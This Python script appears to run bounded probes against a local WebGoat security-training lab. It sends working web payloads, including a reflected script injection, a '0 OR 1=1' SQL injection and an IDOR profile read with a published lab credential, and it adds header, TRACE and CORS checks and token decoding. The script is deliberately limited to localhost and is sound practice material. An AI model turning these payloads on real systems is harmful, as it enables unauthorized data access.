#!/usr/bin/env python3
"""Bounded read-only probes for the local WebGoat 2025.3 lab.

The script deliberately does not implement the critical classes:

* XXE, SSRF and CSRF are recorded from their lesson pages but never submitted.
* JWT and Java-deserialization material is decoded or fingerprinted only.
* No RCE, no command execution, no upload, no password spray.

The only write-like requests are the two WebGoat assignment submissions that
return a read-only SELECT result (SQL injection) or a reflected assignment
result (XSS). Both are bounded to one baseline and one probe. The IDOR probe
uses the lesson's published throwaway credential (tom/cat) once.

Run on Kali, never on Windows:

    python3 labs/webgoat/probe_readonly.py \
      --cookie-file /tmp/wg-session-cookies.txt \
      --out labs/webgoat/probes-2026-11-14.json \
      --evidence-dir labs/webgoat/evidence/probes-2026-11-14

The cookie file is read-only input and its values are never printed or written
to the evidence directory.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import http.client
import json
import os
import re
import time
import urllib.parse

HOST = "127.0.0.1"
PORT = 8080
BASE_PATH = "/WebGoat"
ALLOWED_METHODS = {"GET", "POST", "OPTIONS", "TRACE"}
MAX_BODY = 2 * 1024 * 1024
USER_AGENT = "Udjat-WebGoat-readonly/1.0"


def load_cookie_header(path: str) -> str:
    """Load a Netscape cookie file into one Cookie header.

    Lines beginning with #HttpOnly_ are real cookies, not comments. The values
    stay in memory only; callers must not print the returned string.
    """
    pairs = []
    with open(path, encoding="utf-8") as handle:
        for line in handle:
            line = line.rstrip("\n")
            if line.startswith("#HttpOnly_"):
                parts = line.split("\t")
                if len(parts) >= 7:
                    pairs.append(f"{parts[5]}={parts[6]}")
                continue
            if not line or line.startswith("#"):
                continue
            parts = line.split("\t")
            if len(parts) >= 7:
                pairs.append(f"{parts[5]}={parts[6]}")
    if not pairs:
        raise SystemExit("no cookies found in the cookie file")
    return "; ".join(pairs)


def redact_headers(headers: dict[str, str]) -> dict[str, str]:
    out = {}
    for key, value in headers.items():
        key = key.lower()
        if key in {"set-cookie", "authorization", "proxy-authorization"}:
            out[key] = "<redacted>"
        else:
            out[key] = value
    return out


class Client:
    """One host-bound HTTP client with a hard method allowlist."""

    def __init__(self, cookie: str, host: str = HOST, port: int = PORT,
                 timeout: float = 10.0):
        if host != "127.0.0.1":
            raise ValueError("this lab client only targets 127.0.0.1")
        self.cookie = cookie
        self.host = host
        self.port = port
        self.timeout = timeout

    def request(self, method: str, path: str, body: bytes | None = None,
                headers: dict[str, str] | None = None) -> dict:
        method = method.upper()
        if method not in ALLOWED_METHODS:
            raise ValueError(f"method {method} is not allowed by this lab probe")
        if not path.startswith("/"):
            raise ValueError("path must start with /")
        hdrs = {
            "User-Agent": USER_AGENT,
            "Accept": "*/*",
            "Connection": "close",
        }
        if headers:
            hdrs.update(headers)
        hdrs.setdefault("Host", f"{self.host}:{self.port}")
        if self.cookie:
            hdrs.setdefault("Cookie", self.cookie)
        if body is not None:
            hdrs["Content-Length"] = str(len(body))
        conn = http.client.HTTPConnection(self.host, self.port,
                                          timeout=self.timeout)
        try:
            conn.putrequest(method, path, skip_host=True,
                            skip_accept_encoding=True)
            for key, value in hdrs.items():
                conn.putheader(key, value)
            conn.endheaders(body)
            response = conn.getresponse()
            raw = response.read(MAX_BODY + 1)
            truncated = len(raw) > MAX_BODY
            raw = raw[:MAX_BODY]
            headers_out = {}
            for key, value in response.getheaders():
                key_l = key.lower()
                headers_out[key_l] = (
                    headers_out[key_l] + ", " + value
                    if key_l in headers_out else value)
            return {
                "method": method,
                "path": path,
                "status": response.status,
                "headers": redact_headers(headers_out),
                "body": raw.decode("utf-8", "replace"),
                "bytes": len(raw),
                "truncated": truncated,
                "sha256": hashlib.sha256(raw).hexdigest(),
                "request_line": f"{method} {path}",
            }
        finally:
            conn.close()

    def get(self, path: str, headers: dict[str, str] | None = None) -> dict:
        return self.request("GET", path, headers=headers)

    def post_form(self, path: str, fields: dict[str, str]) -> dict:
        body = urllib.parse.urlencode(fields).encode()
        return self.request(
            "POST", path, body=body,
            headers={"Content-Type": "application/x-www-form-urlencoded"})


def json_or_empty(response: dict) -> dict:
    try:
        value = json.loads(response.get("body") or "{}")
        return value if isinstance(value, dict) else {}
    except (TypeError, ValueError):
        return {}


def save_raw(evidence_dir: str, probe_id: str, response: dict) -> str:
    """Store raw response for local audit; return a path relative to the lab."""
    os.makedirs(evidence_dir, exist_ok=True)
    filename = f"{probe_id}.txt"
    path = os.path.join(evidence_dir, filename)
    lines = [
        response["request_line"],
        f"status: {response['status']}",
        f"bytes: {response['bytes']}",
        f"sha256: {response['sha256']}",
    ]
    for key, value in response["headers"].items():
        lines.append(f"{key}: {value}")
    lines.extend(["", response["body"]])
    with open(path, "w", encoding="utf-8") as handle:
        handle.write("\n".join(lines))
    return filename


def result(probe_id: str, lesson: str, status: str, summary: str,
           response: dict | None = None, *, confidence: str = "low",
           safety: str = "read-only", extra: dict | None = None) -> dict:
    row = {
        "id": probe_id,
        "lesson": lesson,
        "status": status,
        "confidence": confidence,
        "safety": safety,
        "summary": summary,
    }
    if response is not None:
        row.update({
            "method": response["method"],
            "path": response["path"],
            "http_status": response["status"],
            "bytes": response["bytes"],
            "sha256": response["sha256"],
            "truncated": response["truncated"],
            "_raw": response,
        })
    if extra:
        row.update(extra)
    return row


def probe_xss(client: Client) -> dict:
    lesson = "CrossSiteScripting/attack5a"
    base_path = (
        "/WebGoat/CrossSiteScripting/attack5a?"
        "QTY1=1&QTY2=1&QTY3=1&QTY4=1&field2=111&field1=")
    payload = "<script>alert(42)</script>4128 3214 0002 1999"
    safe = client.get(base_path + "UDFSAFE42%204128%203214%200002%201999",
                      headers={"X-Requested-With": "XMLHttpRequest"})
    attack = client.get(base_path + urllib.parse.quote(payload),
                        headers={"X-Requested-With": "XMLHttpRequest"})
    attack_json = json_or_empty(attack)
    completed = attack_json.get("lessonCompleted") is True
    reflected = "<script>alert(42)" in attack["body"]
    baseline_clean = "UDFSAFE42" not in attack["body"] and "UDFSAFE42" in safe["body"]
    confirmed = completed and reflected and baseline_clean
    summary = (
        "reflected marker is present unescaped and the assignment accepted it"
        if confirmed else
        "the marker was not both reflected and accepted; no XSS confirmation")
    evidence = {
        "baseline_sha256": safe["sha256"],
        "attack_sha256": attack["sha256"],
        "feedback": str(attack_json.get("feedback") or "")[:240],
        "payload_reflected_raw": reflected,
        "baseline_has_safe_marker": "UDFSAFE42" in safe["body"],
        "lesson_completed": completed,
    }
    return result("xss-reflected", lesson,
                  "confirmed" if confirmed else "not_found", summary,
                  attack, confidence="high",
                  safety="one GET; inert alert payload; no stored data",
                  extra=evidence)


def probe_sqli(client: Client) -> dict:
    lesson = "SqlInjection/assignment5b"
    baseline = client.post_form(
        "/WebGoat/SqlInjection/assignment5b",
        {"login_count": "0", "userid": "999999"})
    attack = client.post_form(
        "/WebGoat/SqlInjection/assignment5b",
        {"login_count": "0", "userid": "0 OR 1=1"})
    base_json = json_or_empty(baseline)
    attack_json = json_or_empty(attack)
    base_rows = baseline["body"].count("<br")
    attack_rows = attack["body"].count("<br")
    completed = attack_json.get("lessonCompleted") is True
    query_echoed = "0 OR 1=1" in str(attack_json.get("output") or "")
    confirmed = completed and query_echoed and attack_rows > base_rows
    summary = (
        "numeric field changed a read-only SELECT from no rows to the full "
        "user table and the assignment accepted it"
        if confirmed else
        "the numeric field did not produce a distinct full-table result")
    evidence = {
        "baseline_rows": base_rows,
        "attack_rows": attack_rows,
        "baseline_sha256": baseline["sha256"],
        "attack_sha256": attack["sha256"],
        # The lesson echoes the synthetic user table (including fake card
        # values) in feedback/output. Record only the verdict-bearing prefix.
        "feedback": "You have succeeded" if completed else "not accepted",
        "lesson_completed": completed,
    }
    return result("sqli-numeric", lesson,
                  "confirmed" if confirmed else "not_found", summary,
                  attack, confidence="high",
                  safety="one baseline + one SELECT injection; query only",
                  extra=evidence)


def probe_idor(main_cookie: str, client_factory=Client) -> tuple[dict, list[dict]]:
    lesson = "IDOR"
    client = client_factory(main_cookie)
    login = client.post_form(
        "/WebGoat/IDOR/login", {"username": "tom", "password": "cat"})
    own = client.get("/WebGoat/IDOR/profile",
                     headers={"X-Requested-With": "XMLHttpRequest"})
    own_json = json_or_empty(own)
    own_id = str(own_json.get("userId") or "")
    target_id = "2342388"
    other = client.get(f"/WebGoat/IDOR/profile/{target_id}",
                       headers={"X-Requested-With": "XMLHttpRequest"})
    other_json = json_or_empty(other)
    other_output = str(other_json.get("output") or "")
    completed = other_json.get("lessonCompleted") is True
    target_name = ""
    match = re.search(r"name=([^,}]+)", other_output)
    if match:
        target_name = match.group(1).strip()
    distinct = bool(target_name) and target_name != str(own_json.get("name"))
    confirmed = bool(own_id) and completed and distinct
    summary = (
        f"authenticated as tom (id {own_id}) and read a different profile "
        f"at id {target_id}"
        if confirmed else
        "the adjacent-object read did not return a distinct profile")
    evidence = {
        "login_sha256": login["sha256"],
        "own_id": own_id,
        "own_name": str(own_json.get("name") or "")[:80],
        "target_id": target_id,
        "target_name": target_name[:80],
        "lesson_completed": completed,
    }
    row = result("idor-profile", lesson,
                 "confirmed" if confirmed else "not_found", summary,
                 other, confidence="high",
                 safety="one published throwaway login; two read-only GETs",
                 extra=evidence)
    return row, [login, own, other]


def probe_frame_protection(client: Client) -> dict:
    response = client.get("/WebGoat/login")
    headers = response["headers"]
    xfo = headers.get("x-frame-options", "")
    csp = headers.get("content-security-policy", "")
    has_frame_ancestors = "frame-ancestors" in csp.lower()
    missing = not xfo and not has_frame_ancestors
    summary = (
        "login page has neither X-Frame-Options nor CSP frame-ancestors"
        if missing else
        "a frame protection header is present")
    return result("clickjacking-login", "General/HttpBasics",
                  "confirmed" if missing else "not_found", summary,
                  response, confidence="medium",
                  safety="one GET; no iframe rendered",
                  extra={"x_frame_options": xfo or None,
                         "csp": csp or None,
                         "frame_ancestors": has_frame_ancestors})


def probe_xst(client: Client) -> dict:
    options = client.request("OPTIONS", "/WebGoat/login")
    trace = client.request("TRACE", "/WebGoat/login")
    allow = options["headers"].get("allow", "")
    trace_on = trace["status"] == 200 and "TRACE" in trace["body"].upper()
    summary = (
        "TRACE is enabled and echoes the request"
        if trace_on else
        f"TRACE did not echo; OPTIONS={options['status']} "
        f"TRACE={trace['status']} allow={allow or 'none'}")
    return result("xst", "General/HttpBasics",
                  "confirmed" if trace_on else "not_found", summary,
                  trace, confidence="high",
                  safety="OPTIONS + TRACE only",
                  extra={"options_status": options["status"], "allow": allow})


def probe_cors(client: Client) -> dict:
    response = client.get(
        "/WebGoat/login", headers={"Origin": "https://udjat.invalid"})
    acao = response["headers"].get("access-control-allow-origin", "")
    confirmed = acao in {"*", "https://udjat.invalid"}
    summary = (
        f"cross-origin request was allowed by ACAO={acao}"
        if confirmed else
        "no permissive ACAO header was returned")
    return result("cors-login", "General/HttpBasics",
                  "confirmed" if confirmed else "not_found", summary,
                  response, confidence="high",
                  safety="one GET with a synthetic Origin",
                  extra={"acao": acao or None})


def probe_host_header(client: Client) -> dict:
    canary = "udjat-hh-20261114.invalid"
    baseline = client.get("/WebGoat/login")
    probe = client.get("/WebGoat/login", headers={"Host": canary})
    reflected = canary in probe["body"] or canary in json.dumps(probe["headers"])
    summary = (
        "the synthetic Host value reached the response"
        if reflected else
        "the synthetic Host value was not reflected; no host-header sink")
    return result("host-header", "General/HttpBasics",
                  "inconclusive" if reflected else "not_found", summary,
                  probe, confidence="medium",
                  safety="two GETs; reserved .invalid Host",
                  extra={"baseline_sha256": baseline["sha256"],
                         "reflected": reflected})


def _decode_java_marker(value: str) -> dict:
    try:
        raw = base64.b64decode(value + "=" * (-len(value) % 4), validate=True)
    except (ValueError, TypeError):
        return {}
    return {"bytes": len(raw), "magic": raw[:2].hex(),
            "is_java_serialization": raw[:2] == b"\xac\xed"}


def probe_jwt(client: Client) -> dict:
    response = client.get("/WebGoat/JWT.lesson")
    tokens = re.findall(
        r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+",
        response["body"])
    headers = []
    for token in tokens[:3]:
        try:
            head = token.split(".")[0]
            decoded = json.loads(base64.urlsafe_b64decode(
                head + "=" * (-len(head) % 4)).decode("utf-8"))
            headers.append({"alg": decoded.get("alg"),
                            "typ": decoded.get("typ"), "kid": decoded.get("kid")})
        except (ValueError, TypeError, json.JSONDecodeError):
            continue
    summary = (
        f"found {len(tokens)} JWT material sample(s); header(s)={headers}"
        if tokens else "no JWT material was found in the lesson page")
    return result("jwt-readonly", "JWT",
                  "observation" if tokens else "not_found", summary,
                  response, confidence="low",
                  safety="GET + base64 decode only; no token replay",
                  extra={"token_count": len(tokens), "headers": headers})


def probe_java_deserialization(client: Client) -> dict:
    response = client.get("/WebGoat/InsecureDeserialization.lesson")
    candidates = re.findall(r"rO0AB[A-Za-z0-9+/=]{12,}", response["body"])
    markers = [_decode_java_marker(value) for value in candidates[:3]]
    markers = [marker for marker in markers if marker.get("is_java_serialization")]
    summary = (
        f"found {len(candidates)} Java serialization marker(s); "
        f"decoded magic={markers[0]['magic'] if markers else 'none'}"
        if candidates else
        "no Java serialization marker was found")
    return result("java-deserialization-marker", "InsecureDeserialization",
                  "observation" if markers else "not_found", summary,
                  response, confidence="medium",
                  safety="GET + base64 header decode only; token never submitted",
                  extra={"candidate_count": len(candidates),
                         "decoded": markers[:1]})


def _surface(client: Client, path: str, lesson: str, terms: list[str],
              probe_id: str) -> dict:
    response = client.get(path)
    found = [term for term in terms if term.lower() in response["body"].lower()]
    summary = (
        f"lesson surface mentions: {', '.join(found)}"
        if found else
        "the lesson page did not expose the expected form surface")
    return result(probe_id, lesson, "dossier" if found else "not_found",
                  summary, response, confidence="low",
                  safety="GET only; no form submission",
                  extra={"terms": found})


def probe_menu(client: Client) -> dict:
    response = client.get("/WebGoat/service/lessonmenu.mvc")
    try:
        menu = json.loads(response["body"])
    except ValueError:
        menu = []
    lessons = []
    for category in menu if isinstance(menu, list) else []:
        for child in category.get("children", []):
            if child.get("type") == "LESSON":
                lessons.append({
                    "category": category.get("name"),
                    "name": child.get("name"),
                    "complete": bool(child.get("complete")),
                    "link": child.get("link"),
                })
    complete = sum(1 for row in lessons if row["complete"])
    return result("lesson-menu", "all",
                  "inventory", f"{complete}/{len(lessons)} lessons complete",
                  response, confidence="high",
                  safety="authenticated GET only",
                  extra={"lesson_count": len(lessons),
                         "complete_count": complete,
                         "lessons": lessons})


def run(cookie_file: str, out_path: str, evidence_dir: str) -> dict:
    cookie = load_cookie_header(cookie_file)
    client = Client(cookie)
    probes = []
    raws = []

    for probe in (probe_xss, probe_sqli, probe_frame_protection,
                  probe_xst, probe_cors, probe_host_header,
                  probe_jwt, probe_java_deserialization):
        row = probe(client)
        raw = row.pop("_raw", None)
        if raw is not None:
            row["raw_file"] = save_raw(evidence_dir, row["id"], raw)
            raws.append(raw)
        probes.append(row)

    idor_row, idor_raws = probe_idor(cookie)
    idor_row.pop("_raw", None)
    probes.append(idor_row)
    for index, raw in enumerate(idor_raws):
        row_id = f"idor-{index}"
        save_raw(evidence_dir, row_id, raw)
    idor_row["raw_files"] = [f"idor-{i}.txt" for i in range(len(idor_raws))]

    for row in (
            _surface(client, "/WebGoat/XXE.lesson", "XXE",
                     ["/WebGoat/xxe/simple", "/WebGoat/xxe/content-type",
                      "/WebGoat/xxe/blind", "DOCTYPE", "ENTITY"],
                     "xxe-surface"),
            _surface(client, "/WebGoat/SSRF.lesson", "SSRF",
                     ["/WebGoat/SSRF/task1", "/WebGoat/SSRF/task2",
                      "ifconfig.pro"], "ssrf-surface"),
            _surface(client, "/WebGoat/CSRF.lesson", "CSRF",
                     ["/WebGoat/csrf/basic-get-flag", "confirmFlagVal",
                      "csrf"], "csrf-surface"),
            _surface(client, "/WebGoat/PathTraversal.lesson", "PathTraversal",
                     ["profile-upload", "zip-slip", "PathTraversal/random"],
                     "path-traversal-surface"),
            probe_menu(client)):
        raw = row.pop("_raw", None)
        if raw is not None:
            row["raw_file"] = save_raw(evidence_dir, row["id"], raw)
            raws.append(raw)
        probes.append(row)

    menu = next(row for row in probes if row["id"] == "lesson-menu")

    confirmed = [row["id"] for row in probes if row["status"] == "confirmed"]
    not_found = [row["id"] for row in probes if row["status"] == "not_found"]
    dossier = [row["id"] for row in probes if row["status"] == "dossier"]
    observations = [row["id"] for row in probes if row["status"] == "observation"]
    payload = {
        "generated_at": "2026-11-14",
        "target": "http://127.0.0.1:8080/WebGoat/",
        "method": "bounded read-only probes; critical classes dossier-only",
        "cookie_values_recorded": False,
        "summary": {
            "confirmed": confirmed,
            "not_found": not_found,
            "dossier": dossier,
            "observations": observations,
            "lesson_count": menu.get("lesson_count"),
            "complete_count": menu.get("complete_count"),
        },
        "probes": probes,
    }
    with open(out_path, "w", encoding="utf-8") as handle:
        json.dump(payload, handle, indent=2, sort_keys=False)
    return payload


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--cookie-file", default="/tmp/wg-session-cookies.txt")
    parser.add_argument("--out", default="labs/webgoat/probes-2026-11-14.json")
    parser.add_argument(
        "--evidence-dir", default="labs/webgoat/evidence/probes-2026-11-14")
    args = parser.parse_args()
    payload = run(args.cookie_file, args.out, args.evidence_dir)
    print(json.dumps(payload["summary"], indent=2))
    for row in payload["probes"]:
        print(f"{row['id']}: {row['status']} - {row['summary']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
